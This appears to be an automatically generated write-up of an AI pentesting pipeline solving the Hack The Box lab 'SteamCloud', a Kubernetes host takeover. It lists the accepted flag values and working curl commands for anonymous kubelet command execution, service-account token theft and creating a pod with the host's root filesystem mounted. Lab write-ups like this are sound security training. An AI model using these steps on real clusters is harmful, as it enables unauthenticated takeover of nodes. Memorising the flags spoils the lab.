# SteamCloud (HTB machine 443)

- **Difficulty** 40 (Easy), Linux
- **Started** 2026-11-27T03:59:33Z, IP `10.129.96.167`
- **ArTeX task** 96
- **User flag** `a7be6e14eef96ebcbd51fcca87782c1a` — accepted
- **Root flag** `67aa1ddd7c5119544411efbd3ed39c3d` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 47 blobs referencing `10.129.96.167`.
- ArTeX task `96`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — Unauthenticated kubelet API exec + default SA pod creation leading to full cluster/node takeover (finding #188, `Kubernetes kubelet unauthenticated remote command execution / container escape to host`)

## Evidence-backed expansion

### Enumeration

- Asset: SteamCloud node 10.129.96.167 (single-node minikube, Kubernetes v1.22.3, kubelet on 0.0.0.0:10250). (finding #188)
- Interfaces: POST https://10.129.96.167:10250/run/{namespace}/{pod}/{container} — command execution (primary flaw);; GET https://10.129.96.167:10250/pods, /configz, /metrics, /stats/summary, /healthz — unauthenticated info disclosure;; https://10.129.96.167:8443 (kube-apiserver) reachable from outside and accepting the in-cluster default SA token for pods/create (secondary flaw / privilege boundary failure). (finding #188)
- Parameters: cmd (form body) on /run; the namespace/pod/container path segments. Any pod on the node is in scope; new pods are in scope because the default SA can create them. (finding #188)
- Versions: kubelet/kube-apiserver v1.22.3 (kubeadm/minikube layout; paths under /var/lib/minikube). (finding #188)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #188 (critical, `Kubernetes kubelet unauthenticated remote command execution / container escape to host`) — Unauthenticated kubelet API exec + default SA pod creation leading to full cluster/node takeover**
- **Enumeration / affected scope:** (1) Asset: SteamCloud node 10.129.96.167 (single-node minikube, Kubernetes v1.22.3, kubelet on 0.0.0.0:10250). (2) Interfaces: POST https://10.129.96.167:10250/run/{namespace}/{pod}/{container} — command execution (primary flaw);; GET https://10.129.96.167:10250/pods, /configz, /metrics, /stats/summary, /healthz — unauthenticated info disclosure;; https://10.129.96.167:8443 (kube-apiserver) reachable from outside and accepting the in-cluster default SA token for pods/create (secondary flaw / privilege boundary failure). (3) Parameters: cmd (form body) on /run; the namespace/pod/container path segments. Any pod on the node is in scope; new pods are in scope because the default SA can create them. (4) Versions: kubelet/kube-apiserver v1.22.3 (kubeadm/minikube layout; paths under /var/lib/minikube).
- **Attack path:** The kubelet API on https://10.129.96.167:10250 is reachable from the internet with anonymous authentication enabled (authentication.anonymous.enabled=true) and a permissive authorization mode, so POST /run/<ns>/<pod>/<container> executes arbitrary commands as root inside any running container with no credentials. Chaining that with the unauthenticated GET /pods listing (which discloses volume definitions) and the default service-account token readable inside the default/nginx pod — an SA that is allowed to create pods — an attacker can start a new pod with hostPath: / mounted and then use the same kubelet exec to read the host filesystem as root. Both /root/user.txt and /root/root.txt were read from the host. Severity: critical (unauthenticated root-level RCE and host compromise from the network).
- **Key reproduction steps:** (1) Confirm the kubelet answers anonymously and is configured insecurely: curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' https://10.129.96.167:10250/healthz curl -sk --noproxy '*' https://10.129.96.167:10250/configz | head -c 500 configz shows "authentication":{"...","anonymous":{"enabled":true}} and an authorization mode beginning with Alw… (AlwaysAllow). (2) Enumerate pods and their volume mounts anonymously (reveals the default/nginx container and its hostPath /opt/flag → /root mount): curl -sk --noproxy '*' https://10.129.96.167:10250/pods (3) Execute a command as root in the nginx container via kubelet: curl -sk --noproxy '*' -X POST https://10.129.96.167:10250/run/default/nginx/nginx -d 'cmd=id' # -> HTTP/2 200 uid=0(root) gid=0(root) groups=0(root) (4) Read the user flag from the host-mounted directory and steal the pod's service-account token: <redacted> -sk --noproxy '*' -X POST https://10.129.96.167:10250/run/default/nginx/nginx -d 'cmd=cat /root/user.txt' # -> <hex omitted> curl -sk --noproxy '*' -X POST https://10.129.96.167:10250/run/default/nginx/nginx \ (5) Use the default SA token against the externally reachable API server to create an attacker pod with the host root mounted at /host: TOK=$(cat sa_token.txt) cat > pod.json <<'EOF' {"apiVersion":"v1","kind":"Pod","metadata":{"name":"pwn","namespace":"default"}, "spec":{"containers":[{"name":"c","image":"nginx:1.14.2", "command":["/bin/sh","-c","sleep 100000"], "volumeMounts":[{"name":"h","mountPath":"/host"}]}], "volumes":[{"name":"h","hostPath":{"path":"/"}}],"hostNetwork":true}} curl -sk --noproxy '*' -H "Authorization: Bearer <redacted> -H 'Content-Type: application/json' \ # -> Pod "pwn" (201), resourceVersion 641, owned by system:serviceaccount:default:default (6) Wait for phase: Running, then read the host root flag through the same unauthenticated kubelet exec: curl -sk --noproxy '*' -H "Authorization: Bearer <redacted> \ https://10.129.96.167:8443/api/v1/namespaces/default/pods/pwn/status curl -sk --noproxy '*' -X POST https://10.129.96.167:10250/run/default/pwn/c -d 'cmd=cat /host/root/root.txt' # -> <hex omitted> (Cleanup failed: the default SA is not permitted to delete pods — 403 … cannot delete resource "pods" — so pod pwn was left running with sleep 100000.)
- **Outcome / measured impact:** 1 of 1 anonymous POST /run/default/nginx/nginx requests returned root command output (uid=0(root) gid=0(root) groups=0(root), HTTP/2 200) — no authentication was attempted or required. 8 of 8 pods enumerated anonymously via GET /pods (7 in kube-system, 1 in default), with full volume/mount specs including hostPath /opt/flag, /var/lib/minikube/certs, and /etc/kubernetes. 2 of 2 targeted host files read successfully: user.txt = <hex omitted> (from the nginx pod's /root, i.e. hostPath /opt/flag) and root.txt = <hex omitted> (from /host/root in the attacker-created pod, i.e. host /). 1 of 1 pod-creation attempts with the default SA token succeeded (HTTP 201, resourceVersion: 641), and the container reached phase: Running; exec inside it (/run/default/pwn/c) returned host root files. Defence blocked nothing: 0 authentication challenges, 0 authorization denials on the kubelet endpoints. The only 403 observed was the default SA's inability to delete pods (cleanup), which does not limit exploitation. All of the above was executed live against 10.129.96.167 on 2026-11-27; no static-analysis claims.

### Privilege escalation

- **Single recorded finding covers access and escalation (finding #188):** Unauthenticated kubelet API exec + default SA pod creation leading to full cluster/node takeover The kubelet API on https://10.129.96.167:10250 is reachable from the internet with anonymous authentication enabled (authentication.anonymous.enabled=true) and a permissive authorization mode, so POST /run/<ns>/<pod>/<container> executes arbitrary commands as root inside any running container with no credentials.
  - Impact/outcome detail: Chaining that with the unauthenticated GET /pods listing (which discloses volume definitions) and the default service-account token readable inside the default/nginx pod — an SA that is allowed to create pods — an attacker can start a new pod with hostPath: / mounted and then use the same kubelet exec to read the host filesystem as root.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 443).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=96` has status `done`, completed `2026-11-27T04:06:21.597956+00:00`.
- Findings recorded for this task: 1 (finding IDs #188).

### Source references

- Queue entry: `notes/queue.json` (id 443, slug `steamcloud-443`, state `solved`, retired `true`).
- Task record: `data/tasks/96/` (6 files; task name `HTB SteamCloud (10.129.96.167)`).
- Local ARTEX task DB findings: #188.
- Captured transcripts: `data/transcripts/conv-189.jsonl`, `data/transcripts/exp96-planner.jsonl`, `data/transcripts/exp96-worker-i1246.jsonl`, `data/transcripts/exp96-worker-i1251.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 47 blobs referencing `10.129.96.167`.
- Historical ARTEX run log: `.work/logs/box-443.log` (main checkout).
